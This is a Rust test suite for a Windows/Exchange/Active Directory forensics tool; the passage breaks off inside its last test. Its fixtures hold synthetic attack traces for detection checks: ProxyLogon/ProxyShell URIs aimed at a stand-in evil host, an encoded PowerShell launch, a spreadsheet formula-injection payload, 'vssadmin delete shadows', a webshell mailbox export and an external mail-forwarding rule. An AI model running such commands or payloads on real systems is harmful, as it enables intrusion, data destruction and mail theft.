//! End-to-end DFIR verification suite for `fdai-log-win`:
//! - Binary `.evtx` (ElfFile / ElfChnk / BinXML) streaming & AD/Windows detection
//! - UTF-16LE BOM Windows XML, IIS W3C, and Exchange Server CSV parsing
//! - Multi-stage Kill-Chain correlation across Exchange -> IIS -> Windows -> AD
//! - Executive Korean & English Excel (`.xlsx`) workbook OOXML structure, charts, explanations,
//!   formula-injection neutralization, and `--mask-pii` redaction
//! - Clean benign baseline with zero false positives
#![forbid(unsafe_code)]
#![deny(clippy::all)]

use std::collections::BTreeMap;
use std::fs;
use std::io::Read;
use std::path::PathBuf;
use std::sync::atomic::{AtomicU64, Ordering};

use flate2::read::DeflateDecoder;

use fdai_log_win::detectors::{run_onprem_analysis, AnalyzeOptions};
use fdai_log_win::evtx_parser::{EVTX_CHUNK_HEADER_SIZE, EVTX_CHUNK_SIZE, EVTX_FILE_HEADER_SIZE};
use fdai_log_win::model::{BreachVerdict, Severity};
use fdai_log_win::run_cli;
use fdai_log_win::time_util::{parse_flexible_timestamp_ms, unix_ms_to_filetime, unix_ms_to_iso_utc};

static TEST_SEQ: AtomicU64 = AtomicU64::new(1);

fn make_temp_dir(label: &str) -> Result<PathBuf, String> {
    let seq = TEST_SEQ.fetch_add(1, Ordering::Relaxed);
    let dir = std::env::temp_dir().join(format!(
        "fdai-log-win-test-{}-{}-{seq}",
        label,
        std::process::id()
    ));
    fs::create_dir_all(&dir).map_err(|e| format!("create temp dir failed: {e}"))?;
    Ok(dir)
}

type SyntheticEvtxSpec<'a> = (u64, i64, u32, &'a str, &'a str, &'a str, &'a [(&'a str, &'a str)]);

/// Build a spec-compliant binary `.evtx` file with real BinXML records for integration testing.
fn build_synthetic_evtx(events: &[SyntheticEvtxSpec<'_>]) -> Vec<u8> {
    let mut out = vec![0u8; EVTX_FILE_HEADER_SIZE + EVTX_CHUNK_SIZE];
    out[..8].copy_from_slice(b"ElfFile\0");
    out[42..44].copy_from_slice(&1u16.to_le_bytes());

    let chunk = &mut out[EVTX_FILE_HEADER_SIZE..];
    chunk[..8].copy_from_slice(b"ElfChnk\0");

    let mut pos = EVTX_CHUNK_HEADER_SIZE;
    for &(rec_id, ts_ms, eid, channel, provider, computer, data) in events {
        let rec_start = pos;
        let mut cur = rec_start + 24;
        put(chunk, &mut cur, &[0x0f, 0x01, 0x01, 0x00]);
        open_elem(chunk, &mut cur, "Event", &[]);
        open_elem(chunk, &mut cur, "System", &[]);
        empty_elem(chunk, &mut cur, "Provider", &[("Name", provider)]);
        text_elem(chunk, &mut cur, "EventID", &[], &eid.to_string());
        let iso = unix_ms_to_iso_utc(ts_ms);
        empty_elem(chunk, &mut cur, "TimeCreated", &[("SystemTime", &iso)]);
        text_elem(chunk, &mut cur, "Channel", &[], channel);
        text_elem(chunk, &mut cur, "Computer", &[], computer);
        put(chunk, &mut cur, &[0x04]); // </System>
        open_elem(chunk, &mut cur, "EventData", &[]);
        for &(k, v) in data {
            text_elem(chunk, &mut cur, "Data", &[("Name", k)], v);
        }
        put(chunk, &mut cur, &[0x04, 0x04, 0x00]); // </EventData></Event> EOF

        let rec_size = (cur - rec_start + 4) as u32;
        chunk[rec_start..rec_start + 4].copy_from_slice(&0x0000_2a2au32.to_le_bytes());
        chunk[rec_start + 4..rec_start + 8].copy_from_slice(&rec_size.to_le_bytes());
        chunk[rec_start + 8..rec_start + 16].copy_from_slice(&rec_id.to_le_bytes());
        let ft = unix_ms_to_filetime(ts_ms).unwrap_or(0);
        chunk[rec_start + 16..rec_start + 24].copy_from_slice(&ft.to_le_bytes());
        chunk[cur..cur + 4].copy_from_slice(&rec_size.to_le_bytes());
        pos = cur + 4;
    }
    chunk[48..52].copy_from_slice(&(pos as u32).to_le_bytes());
    seal_file_header(&mut out);
    out
}

fn put(buf: &mut [u8], pos: &mut usize, src: &[u8]) {
    buf[*pos..*pos + src.len()].copy_from_slice(src);
    *pos += src.len();
}

fn inline_name(buf: &mut [u8], pos: &mut usize, name: &str) {
    let u16s: Vec<u16> = name.encode_utf16().collect();
    put(buf, pos, &0u32.to_le_bytes());
    put(buf, pos, &0u16.to_le_bytes());
    put(buf, pos, &(u16s.len() as u16).to_le_bytes());
    for c in u16s {
        put(buf, pos, &c.to_le_bytes());
    }
    put(buf, pos, &0u16.to_le_bytes());
}

fn inline_val(buf: &mut [u8], pos: &mut usize, val: &str) {
    let u16s: Vec<u16> = val.encode_utf16().collect();
    put(buf, pos, &[0x05, 0x01]);
    put(buf, pos, &(u16s.len() as u16).to_le_bytes());
    for c in u16s {
        put(buf, pos, &c.to_le_bytes());
    }
}

fn elem_hdr(buf: &mut [u8], pos: &mut usize, name: &str, attrs: &[(&str, &str)]) {
    let tok = if attrs.is_empty() { 0x01u8 } else { 0x41u8 };
    put(buf, pos, &[tok]);
    put(buf, pos, &0xffffu16.to_le_bytes());
    put(buf, pos, &0u32.to_le_bytes());
    let noff = (*pos + 4) as u32;
    put(buf, pos, &noff.to_le_bytes());
    inline_name(buf, pos, name);
    if !attrs.is_empty() {
        let sz_pos = *pos;
        put(buf, pos, &0u32.to_le_bytes());
        let start = *pos;
        for (idx, &(ak, av)) in attrs.iter().enumerate() {
            let atok = if idx + 1 < attrs.len() { 0x46u8 } else { 0x06u8 };
            put(buf, pos, &[atok]);
            let aoff = (*pos + 4) as u32;
            put(buf, pos, &aoff.to_le_bytes());
            inline_name(buf, pos, ak);
            inline_val(buf, pos, av);
        }
        let lsz = (*pos - start) as u32;
        buf[sz_pos..sz_pos + 4].copy_from_slice(&lsz.to_le_bytes());
    }
}

fn open_elem(buf: &mut [u8], pos: &mut usize, name: &str, attrs: &[(&str, &str)]) {
    elem_hdr(buf, pos, name, attrs);
    put(buf, pos, &[0x02]);
}

fn empty_elem(buf: &mut [u8], pos: &mut usize, name: &str, attrs: &[(&str, &str)]) {
    elem_hdr(buf, pos, name, attrs);
    put(buf, pos, &[0x03]);
}

fn text_elem(buf: &mut [u8], pos: &mut usize, name: &str, attrs: &[(&str, &str)], val: &str) {
    elem_hdr(buf, pos, name, attrs);
    put(buf, pos, &[0x02]);
    inline_val(buf, pos, val);
    put(buf, pos, &[0x04]);
}

/// Extract XML entries from an `.xlsx` (ZIP) archive for structural & content assertions.
fn extract_zip_entries(zip_bytes: &[u8]) -> Result<BTreeMap<String, String>, String> {
    let mut out = BTreeMap::new();
    let eocd = (0..=zip_bytes.len().saturating_sub(22))
        .rev()
        .find(|&i| zip_bytes[i..i + 4] == [0x50, 0x4b, 0x05, 0x06])
        .ok_or_else(|| String::from("xlsx missing EOCD"))?;
    let cd_size = u32::from_le_bytes([
        zip_bytes[eocd + 12],
        zip_bytes[eocd + 13],
        zip_bytes[eocd + 14],
        zip_bytes[eocd + 15],
    ]) as usize;
    let cd_off = u32::from_le_bytes([
        zip_bytes[eocd + 16],
        zip_bytes[eocd + 17],
        zip_bytes[eocd + 18],
        zip_bytes[eocd + 19],
    ]) as usize;

    let mut pos = cd_off;
    let cd_end = cd_off + cd_size;
    while pos + 46 <= cd_end && zip_bytes[pos..pos + 4] == [0x50, 0x4b, 0x01, 0x02] {
        let method = u16::from_le_bytes([zip_bytes[pos + 10], zip_bytes[pos + 11]]);
        let comp_sz = u32::from_le_bytes([
            zip_bytes[pos + 20],
            zip_bytes[pos + 21],
            zip_bytes[pos + 22],
            zip_bytes[pos + 23],
        ]) as usize;
        let name_len = u16::from_le_bytes([zip_bytes[pos + 28], zip_bytes[pos + 29]]) as usize;
        let extra_len = u16::from_le_bytes([zip_bytes[pos + 30], zip_bytes[pos + 31]]) as usize;
        let comment_len = u16::from_le_bytes([zip_bytes[pos + 32], zip_bytes[pos + 33]]) as usize;
        let l_off = u32::from_le_bytes([
            zip_bytes[pos + 42],
            zip_bytes[pos + 43],
            zip_bytes[pos + 44],
            zip_bytes[pos + 45],
        ]) as usize;
        let name = String::from_utf8_lossy(&zip_bytes[pos + 46..pos + 46 + name_len]).to_string();
        pos += 46 + name_len + extra_len + comment_len;

        let lname = u16::from_le_bytes([zip_bytes[l_off + 26], zip_bytes[l_off + 27]]) as usize;
        let lextra = u16::from_le_bytes([zip_bytes[l_off + 28], zip_bytes[l_off + 29]]) as usize;
        let data_start = l_off + 30 + lname + lextra;
        let slice = &zip_bytes[data_start..data_start + comp_sz];

        let raw = if method == 0 {
            slice.to_vec()
        } else if method == 8 {
            let mut dec = DeflateDecoder::new(slice);
            let mut buf = Vec::new();
            dec.read_to_end(&mut buf)
                .map_err(|e| format!("deflate error on {name}: {e}"))?;
            buf
        } else {
            continue;
        };
        if name.ends_with(".xml") || name.ends_with(".rels") {
            out.insert(name, String::from_utf8_lossy(&raw).to_string());
        }
    }
    Ok(out)
}

#[test]
fn full_onprem_breach_scenario_evtx_exchange_iis_xml_and_excel_report() -> Result<(), String> {
    let dir = make_temp_dir("breach-e2e")?;
    let logs_dir = dir.join("evidence");
    fs::create_dir_all(&logs_dir).map_err(|e| e.to_string())?;

    let base_ts = parse_flexible_timestamp_ms("2026-12-15T10:00:00Z")
        .ok_or_else(|| String::from("failed to parse base timestamp"))?;

    // 1) Binary .evtx file with AD DCSync, Kerberoasting burst, Privileged Group Add, Webshell RCE, Service Persist, and Log Clear
    let evtx_bytes = build_synthetic_evtx(&[
        (
            1001,
            base_ts + 10_000,
            4688,
            "Security",
            "Microsoft-Windows-Security-Auditing",
            "EXCH01.corp.example.invalid",
            &[
                ("SubjectDomainName", "CORP"),
                ("SubjectUserName", "svc_backup"),
                ("ParentProcessName", r"C:\Windows\System32\inetsrv\w3wp.exe"),
                ("NewProcessName", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"),
                ("CommandLine", "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQ=="),
            ],
        ),
        (
            1002,
            base_ts + 20_000,
            7045,
            "System",
            "Service Control Manager",
            "EXCH01.corp.example.invalid",
            &[
                ("ServiceName", "PSEXESVC"),
                ("ImagePath", r"%COMSPEC% /c powershell -enc AAA"),
                ("SubjectUserName", "svc_backup"),
            ],
        ),
        (
            1003,
            base_ts + 30_000,
            4769,
            "Security",
            "Microsoft-Windows-Security-Auditing",
            "DC01.corp.example.invalid",
            &[
                ("TargetUserName", "svc_backup"),
                ("ServiceName", "MSSQLSvc/sql01.corp.example.invalid"),
                ("TicketEncryptionType", "0x17"),
                ("IpAddress", "10.10.1.50"),
            ],
        ),
        (
            1004,
            base_ts + 35_000,
            4769,
            "Security",
            "Microsoft-Windows-Security-Auditing",
            "DC01.corp.example.invalid",
            &[
                ("TargetUserName", "svc_backup"),
                ("ServiceName", "HTTP/exch01.corp.example.invalid"),
                ("TicketEncryptionType", "0x17"),
                ("IpAddress", "10.10.1.50"),
            ],
        ),
        (
            1005,
            base_ts + 40_000,
            4769,
            "Security",
            "Microsoft-Windows-Security-Auditing",
            "DC01.corp.example.invalid",
            &[
                ("TargetUserName", "svc_backup"),
                ("ServiceName", "exchangeMDB/exch01.corp.example.invalid"),
                ("TicketEncryptionType", "0x17"),
                ("IpAddress", "10.10.1.50"),
            ],
        ),
        (
            1006,
            base_ts + 50_000,
            4662,
            "Security",
            "Microsoft-Windows-Security-Auditing",
            "DC01.corp.example.invalid",
            &[
                ("SubjectDomainName", "CORP"),
                ("SubjectUserName", "svc_backup"),
                ("ObjectName", "DC=corp,DC=example,DC=invalid"),
                ("Properties", "{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}"),
            ],
        ),
        (
            1007,
            base_ts + 60_000,
            4728,
            "Security",
            "Microsoft-Windows-Security-Auditing",
            "DC01.corp.example.invalid",
            &[
                ("SubjectDomainName", "CORP"),
                ("SubjectUserName", "svc_backup"),
                ("TargetUserName", "Domain Admins"),
                ("MemberName", "CN=backdoor_adm,CN=Users,DC=corp,DC=example,DC=invalid"),
            ],
        ),
        (
            1008,
            base_ts + 70_000,
            1102,
            "Security",
            "Microsoft-Windows-Eventlog",
            "DC01.corp.example.invalid",
            &[
                ("SubjectDomainName", "CORP"),
                ("SubjectUserName", "svc_backup"),
            ],
        ),
    ]);
    fs::write(logs_dir.join("Security.evtx"), &evtx_bytes).map_err(|e| e.to_string())?;

    // 2) IIS W3C Extended Log with ProxyLogon, ProxyShell, Webshell POST 200, and Excel formula-injection attempt in UA
    let iis_log = "\
#Software: Microsoft Internet Information Services 10.0\r\n\
#Fields: date time s-computername cs-method cs-uri-stem cs-uri-query c-ip cs-username cs(User-Agent) sc-status\r\n\
2026-12-15 09:58:00 EXCH01 POST /ecp/y.js X-AnonResource-Backend=localhost/ecp/default.flt&a=~1942062522 203.0.113.55 - python-requests/2.31 200\r\n\
2026-12-15 09:58:30 EXCH01 POST /autodiscover/autodiscover.json @evil.invalid/powershell/?Email=autodiscover/autodiscover.json%3F@evil.invalid 203.0.113.55 - python-requests/2.31 200\r\n\
2026-12-15 09:59:10 EXCH01 POST /owa/auth/errorEE.aspx - 203.0.113.55 - =cmd|'/C+calc'!A0 200\r\n\
2026-12-15 09:59:20 EXCH01 GET /owa/auth/logon.aspx - 10.10.2.15 corp\\normaluser Mozilla/5.0 200\r\n";
    fs::write(logs_dir.join("u_ex261215.log"), iis_log).map_err(|e| e.to_string())?;

    // 3) Exchange CmdletInfra CSV Log with MailboxExportRequest + BEC InboxRule
    let exch_csv = "\
#Software: Microsoft Exchange Server\r\n\
#Fields: DateTime,ServerHostname,AuthenticatedUser,ClientIPAddress,Cmdlet,Parameters\r\n\
2026-12-15T10:02:00Z,EXCH01,CORP\\svc_backup,203.0.113.55,New-MailboxExportRequest,-Mailbox ceo -FilePath \\\\EXCH01\\c$\\inetpub\\wwwroot\\aspnet_client\\shell.aspx\r\n\
2026-12-15T10:02:30Z,EXCH01,CORP\\svc_backup,203.0.113.55,New-InboxRule,-Name hide -ForwardTo attacker@external.invalid -DeleteMessage $true\r\n";
    fs::write(logs_dir.join("CmdletInfra_20261215.log"), exch_csv).map_err(|e| e.to_string())?;

    // 4) UTF-16LE BOM Windows XML export with Ransomware VSS deletion & Defender tamper
    let xml_text = "\
<Events>\r\n\
<Event><System><Provider Name=\"Microsoft-Windows-PowerShell\"/><EventID>4104</EventID><TimeCreated SystemTime=\"2026-12-15T10:03:00Z\"/><EventRecordID>9001</EventRecordID><Channel>Microsoft-Windows-PowerShell/Operational</Channel><Computer>EXCH01.corp.example.invalid</Computer></System><EventData><Data Name=\"ScriptBlockText\">vssadmin delete shadows /all /quiet</Data></EventData></Event>\r\n\
<Event><System><Provider Name=\"Microsoft-Windows-Windows Defender\"/><EventID>5001</EventID><TimeCreated SystemTime=\"2026-12-15T10:03:15Z\"/><EventRecordID>9002</EventRecordID><Channel>Microsoft-Windows-Windows Defender/Operational</Channel><Computer>EXCH01.corp.example.invalid</Computer></System><EventData><Data Name=\"Product Name\">Microsoft Defender Antivirus</Data></EventData></Event>\r\n\
</Events>\r\n";
    let mut utf16_bytes = vec![0xffu8, 0xfe];
    for u in xml_text.encode_utf16() {
        utf16_bytes.extend_from_slice(&u.to_le_bytes());
    }
    fs::write(logs_dir.join("PowerShell_Defender_UTF16.xml"), &utf16_bytes)
        .map_err(|e| e.to_string())?;

    // Run engine directly to verify every single detection & kill-chain
    let report = run_onprem_analysis(&AnalyzeOptions {
        inputs: vec![logs_dir.clone()],
        max_timeline_rows: 1000,
        quiet: true,
        ..AnalyzeOptions::default()
    })?;

    assert_eq!(report.verdict, BreachVerdict::LikelyCompromised);
    assert!(report.anti_forensics_detected, "Event 1102 must flag anti-forensics");
    assert!(report.files_scanned >= 4);
    assert!(!report.kill_chains.is_empty(), "must correlate multi-stage kill-chains");

    let triggered: Vec<&str> = report
        .rule_summaries
        .iter()
        .map(|r| r.rule_id.as_str())
        .collect();
    for expected in [
        "AD-DCSYNC-001",
        "AD-KERBEROAST-002",
        "AD-PRIV-ESC-007",
        "WIN-LOG-CLEAR-001",
        "WIN-WEBSHELL-PROC-004",
        "WIN-SVC-PERSIST-002",
        "WIN-RANSOM-006",
        "WIN-DEFENDER-TAMPER-007",
        "EXCH-PROXYLOGON-001",
        "EXCH-PROXYNOTSHELL-003",
        "EXCH-WEBSHELL-004",
        "EXCH-CMDLET-EXFIL-005",
    ] {
        assert!(
            triggered.contains(&expected),
            "missing expected rule `{expected}` in triggered set: {triggered:?}"
        );
    }

    // Verify zero writes occurred inside the read-only evidence directory
    let evidence_entries: Vec<String> = fs::read_dir(&logs_dir)
        .map_err(|e| e.to_string())?
        .filter_map(|e| e.ok().map(|x| x.file_name().to_string_lossy().to_string()))
        .collect();
    assert_eq!(
        evidence_entries.len(),
        4,
        "forensic evidence directory must stay untouched (no sidecar files written): {evidence_entries:?}"
    );

    // Run full CLI to produce Korean Excel, Masked Excel, Markdown, CSV, and JSON reports
    let xlsx_ko = dir.join("breach-ko.xlsx");
    let xlsx_masked = dir.join("breach-masked.xlsx");
    let md_path = dir.join("breach.md");
    let csv_path = dir.join("breach.csv");
    let json_path = dir.join("breach.json");

    run_cli(&[
        String::from("analyze"),
        logs_dir.display().to_string(),
        String::from("--report-xlsx"),
        xlsx_ko.display().to_string(),
        String::from("--report-md"),
        md_path.display().to_string(),
        String::from("--report-csv"),
        csv_path.display().to_string(),
        String::from("--report-json"),
        json_path.display().to_string(),
        String::from("--lang"),
        String::from("ko"),
        String::from("--quiet"),
    ])?;

    let raw_xlsx = fs::read(&xlsx_ko).map_err(|e| e.to_string())?;
    assert!(raw_xlsx.len() > 15_000, "Excel workbook should contain rich styled sheets and charts");
    let entries = extract_zip_entries(&raw_xlsx)?;
    let workbook_xml = entries
        .get("xl/workbook.xml")
        .ok_or_else(|| String::from("missing xl/workbook.xml"))?;
    for expected_tab in [
        "00_침해분석요약",
        "01_서버별_문제요약",
        "탐지해설",
        "킬체인상관분석",
        "공격행위상세추적",
        "암호탈취심층분석",
        "포렌식타임라인",
        "의심호스트위험도",
        "의심계정및IP",
        "IIS웹트래픽현황",
        "즉시조치계획",
        "일자별추이",
        "긴급차단_병목",
        "검사_체크리스트",
        "보안용어_패턴해설",
        "증거_파일현황",
    ] {
        assert!(
            workbook_xml.contains(expected_tab),
            "missing Korean worksheet tab `{expected_tab}` in xl/workbook.xml"
        );
    }
    // Empty domain sheets with no input telemetry MUST be omitted (no meaningless blank tabs).
    assert!(
        !workbook_xml.contains("HTTPERR커널오류"),
        "empty HTTPERR sheet must not be created when no HTTPERR logs were supplied"
    );
    assert!(
        !workbook_xml.contains("16_용어및규칙사전"),
        "static filler glossary sheet must not be created"
    );
    assert!(
        entries.keys().any(|k| k.starts_with("xl/charts/chart")),
        "Excel workbook must include embedded native charts"
    );
    let combined_xml: String = entries.values().cloned().collect();
    assert!(combined_xml.contains("AD-DCSYNC-001"));
    assert!(combined_xml.contains("EXCH-PROXYLOGON-001"));
    assert!(combined_xml.contains("EventRecordID:1006"));
    assert!(combined_xml.contains("203.0.113.55"));
    assert!(
        combined_xml.contains("krbtgt"),
        "Korean remediation explanation must include krbtgt guidance for DCSync"
    );

    // Verify --mask-pii works and generates English Excel cleanly
    run_cli(&[
        String::from("analyze"),
        logs_dir.display().to_string(),
        String::from("--report-xlsx"),
        xlsx_masked.display().to_string(),
        String::from("--lang"),
        String::from("en"),
        String::from("--mask-pii"),
        String::from("--quiet"),
    ])?;
    let masked_bytes = fs::read(&xlsx_masked).map_err(|e| e.to_string())?;
    let masked_entries = extract_zip_entries(&masked_bytes)?;
    let masked_wb = masked_entries
        .get("xl/workbook.xml")
        .ok_or_else(|| String::from("missing masked workbook.xml"))?;
    assert!(masked_wb.contains("01_Server_Summary"));
    assert!(masked_wb.contains("Findings_Guide"));
    assert!(masked_wb.contains("Audit_Checklist"));
    assert!(masked_wb.contains("Evidence_Custody"));

    assert!(fs::read_to_string(&md_path).map_err(|e| e.to_string())?.contains("AD-DCSYNC-001"));
    assert!(fs::read_to_string(&csv_path).map_err(|e| e.to_string())?.contains("EXCH-WEBSHELL-004"));
    assert!(fs::read_to_string(&json_path).map_err(|e| e.to_string())?.contains("fdai.log_win_dfir.v4"));

    let _ = fs::remove_dir_all(&dir);
    Ok(())
}

#[test]
fn clean_benign_logs_produce_zero_false_positives() -> Result<(), String> {
    let dir = make_temp_dir("clean-baseline")?;
    let iis_clean = "\
#Software: Microsoft Internet Information Services 10.0\r\n\
#Fields: date time s-computername cs-method cs-uri-stem cs-uri-query c-ip cs-username cs(User-Agent) sc-status\r\n\
2026-12-15 08:00:00 EXCH01 GET /owa/auth/logon.aspx - 10.20.1.5 corp\\alice Mozilla/5.0 200\r\n\
2026-12-15 08:01:00 EXCH01 POST /ews/exchange.asmx - 10.20.1.6 corp\\bob Microsoft+Outlook 200\r\n";
    let log_path = dir.join("clean_iis.log");
    fs::write(&log_path, iis_clean).map_err(|e| e.to_string())?;

    let report = run_onprem_analysis(&AnalyzeOptions {
        inputs: vec![log_path],
        max_timeline_rows: 100,
        quiet: true,
        ..AnalyzeOptions::default()
    })?;

    assert_eq!(report.verdict, BreachVerdict::NoMajorIndicators);
    assert_eq!(report.total_findings, 0);
    assert!(report.kill_chains.is_empty());

    let _ = fs::remove_dir_all(&dir);
    Ok(())
}

/// Build a minimal valid Stored ZIP archive containing `(name, bytes)` members.
fn build_stored_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut cd = Vec::new();
    for &(name, data) in entries {
        let local_off = out.len() as u32;
        let nb = name.as_bytes();
        // Local file header
        out.extend_from_slice(&[0x50, 0x4b, 0x03, 0x04]);
        out.extend_from_slice(&20u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes()); // method=0 (stored)
        out.extend_from_slice(&0u32.to_le_bytes()); // mod time/date
        out.extend_from_slice(&0u32.to_le_bytes()); // crc32 (unused by reader)
        out.extend_from_slice(&(data.len() as u32).to_le_bytes());
        out.extend_from_slice(&(data.len() as u32).to_le_bytes());
        out.extend_from_slice(&(nb.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(nb);
        out.extend_from_slice(data);

        // Central directory header
        cd.extend_from_slice(&[0x50, 0x4b, 0x01, 0x02]);
        cd.extend_from_slice(&20u16.to_le_bytes());
        cd.extend_from_slice(&20u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u32.to_le_bytes());
        cd.extend_from_slice(&0u32.to_le_bytes());
        cd.extend_from_slice(&(data.len() as u32).to_le_bytes());
        cd.extend_from_slice(&(data.len() as u32).to_le_bytes());
        cd.extend_from_slice(&(nb.len() as u16).to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u32.to_le_bytes());
        cd.extend_from_slice(&local_off.to_le_bytes());
        cd.extend_from_slice(nb);
    }
    let cd_off = out.len() as u32;
    let cd_size = cd.len() as u32;
    out.extend_from_slice(&cd);
    // EOCD
    out.extend_from_slice(&[0x50, 0x4b, 0x05, 0x06]);
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&cd_size.to_le_bytes());
    out.extend_from_slice(&cd_off.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out
}

#[test]
fn zip_archive_with_evtx_spray_breakout_pth_adcs_sysmon_and_date_filter() -> Result<(), String> {
    let dir = make_temp_dir("zip-advanced")?;
    let day1 = parse_flexible_timestamp_ms("2026-12-14T12:00:00Z")
        .ok_or_else(|| String::from("bad day1"))?;
    let day2 = parse_flexible_timestamp_ms("2026-12-15T12:00:00Z")
        .ok_or_else(|| String::from("bad day2"))?;

    let evtx = build_synthetic_evtx(&[
        // Day 1 benign/excluded event when filtering to 2026-12-15
        (
            2001,
            day1,
            4662,
            "Security",
            "Microsoft-Windows-Security-Auditing",
            "DC01",
            &[
                ("SubjectUserName", "old_actor"),
                ("Properties", "{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}"),
            ],
        ),
        // Day 2 Password spray (5 distinct accounts) + Breakout (4624)
        (2002, day2 + 1_000, 4625, "Security", "Audit", "DC01", &[("TargetUserName", "u1"), ("IpAddress", "198.51.100.77")]),
        (2003, day2 + 2_000, 4625, "Security", "Audit", "DC01", &[("TargetUserName", "u2"), ("IpAddress", "198.51.100.77")]),
        (2004, day2 + 3_000, 4625, "Security", "Audit", "DC01", &[("TargetUserName", "u3"), ("IpAddress", "198.51.100.77")]),
        (2005, day2 + 4_000, 4625, "Security", "Audit", "DC01", &[("TargetUserName", "u4"), ("IpAddress", "198.51.100.77")]),
        (2006, day2 + 5_000, 4625, "Security", "Audit", "DC01", &[("TargetUserName", "u5"), ("IpAddress", "198.51.100.77")]),
        (2007, day2 + 6_000, 4624, "Security", "Audit", "DC01", &[("TargetUserName", "u5"), ("IpAddress", "198.51.100.77"), ("LogonType", "3")]),
        // Pass-the-Hash (LogonType 9 + seclogo)
        (
            2008,
            day2 + 7_000,
            4624,
            "Security",
            "Audit",
            "SRV02",
            &[
                ("TargetUserName", "adm_ops"),
                ("LogonType", "9"),
                ("LogonProcessName", "seclogo"),
                ("AuthenticationPackageName", "Negotiate"),
            ],
        ),
        // ADCS ESC4 template modification (5136)
        (
            2009,
            day2 + 8_000,
            5136,
            "Security",
            "Audit",
            "DC01",
            &[
                ("SubjectUserName", "u5"),
                ("ObjectDN", "CN=SubCA,CN=Certificate Templates,CN=Public Key Services,pKICertificateTemplate"),
                ("AttributeLDAPDisplayName", "nTSecurityDescriptor"),
            ],
        ),
        // Sysmon 10 LSASS credential dump & Sysmon 11 Webshell file create
        (
            2010,
            day2 + 9_000,
            10,
            "Microsoft-Windows-Sysmon/Operational",
            "Microsoft-Windows-Sysmon",
            "SRV02",
            &[
                ("SourceImage", r"C:\Users\Public\dump.exe"),
                ("TargetImage", r"C:\Windows\System32\lsass.exe"),
                ("GrantedAccess", "0x1010"),
            ],
        ),
        (
            2011,
            day2 + 10_000,
            11,
            "Microsoft-Windows-Sysmon/Operational",
            "Microsoft-Windows-Sysmon",
            "EXCH01",
            &[
                ("Image", r"C:\Windows\System32\inetsrv\w3wp.exe"),
                ("TargetFilename", r"C:\inetpub\wwwroot\aspnet_client\system_web\shell.aspx"),
            ],
        ),
    ]);

    let zip_bytes = build_stored_zip(&[("collected/Security_and_Sysmon.evtx", &evtx)]);
    let zip_path = dir.join("ir_bundle.zip");
    fs::write(&zip_path, &zip_bytes).map_err(|e| e.to_string())?;

    let from_day2 = parse_flexible_timestamp_ms("2026-12-15T00:00:00Z");
    let to_day2 = parse_flexible_timestamp_ms("2026-12-15T23:59:59Z");
    let report = run_onprem_analysis(&AnalyzeOptions {
        inputs: vec![zip_path],
        from_ms: from_day2,
        to_ms: to_day2,
        max_timeline_rows: 500,
        quiet: true,
        ..AnalyzeOptions::default()
    })?;

    assert_eq!(report.skipped_out_of_window, 1, "Day 1 event must be excluded by date window");
    let rules: Vec<&str> = report.rule_summaries.iter().map(|r| r.rule_id.as_str()).collect();
    for expected in [
        "AD-SPRAY-006",
        "AD-PTH-005",
        "AD-ADCS-009",
        "AD-CRED-DUMP-010",
        "WIN-SYSMON-PERSIST-009",
    ] {
        assert!(rules.contains(&expected), "missing `{expected}` in {rules:?}");
    }
    assert!(
        !rules.contains(&"AD-DCSYNC-001"),
        "Day 1 DCSync event must not appear when filtered to Day 2"
    );

    let _ = fs::remove_dir_all(&dir);
    Ok(())
}

#[test]
fn httperr_iis_iishc_proxy_korean_csv_and_ad_deep_attribution_end_to_end() -> Result<(), String> {
    use fdai_contracts::xlsx_workbook::WorkbookLocale;
    use fdai_log_win::model::MaskScope;
    use fdai_log_win::xlsx_report::{render_onprem_xlsx_bytes, XlsxReportOptions};
    use fdai_log_win::{parse_interactive_mask_choice, parse_mask_scope_flag};

    // 1. Verify interactive mask prompt & flag parsers
    assert_eq!(parse_interactive_mask_choice(""), MaskScope::None);
    assert_eq!(parse_interactive_mask_choice("1"), MaskScope::None);
    assert_eq!(parse_interactive_mask_choice("2"), MaskScope::All);
    assert_eq!(parse_interactive_mask_choice("3"), MaskScope::IpOnly);
    assert_eq!(parse_interactive_mask_choice("4"), MaskScope::AccountOnly);
    assert_eq!(parse_mask_scope_flag("ip")?, MaskScope::IpOnly);
    assert_eq!(parse_mask_scope_flag("account")?, MaskScope::AccountOnly);

    let dir = make_temp_dir("v2-full")?;

    // 2. HTTPERR kernel error log (Malformed probes + Slowloris + AppPool drops)
    let httperr = "\
#Software: Microsoft HTTP API 2.0\r\n\
#Version: 1.0\r\n\
#Fields: date time c-ip c-port s-ip s-port cs-version cs-method cs-uri streamid sc-status s-siteid s-reason s-queuename\r\n\
2026-12-15 10:00:01 198.51.100.88 50101 10.10.1.5 443 HTTP/1.1 GET /owa/bad - 400 - BadRequest -\r\n\
2026-12-15 10:00:02 198.51.100.88 50102 10.10.1.5 443 HTTP/1.1 GET /owa/bad2 - 400 - Header -\r\n\
2026-12-15 10:00:03 198.51.100.88 50103 10.10.1.5 443 HTTP/1.1 BADVERB / - 400 - Verb -\r\n\
2026-12-15 10:00:04 198.51.100.88 50104 10.10.1.5 443 HTTP/1.1 GET /long - 400 - FieldLength -\r\n\
2026-12-15 10:00:05 198.51.100.88 50105 10.10.1.5 443 HTTP/1.1 GET /smuggle - 400 - BadRequest -\r\n\
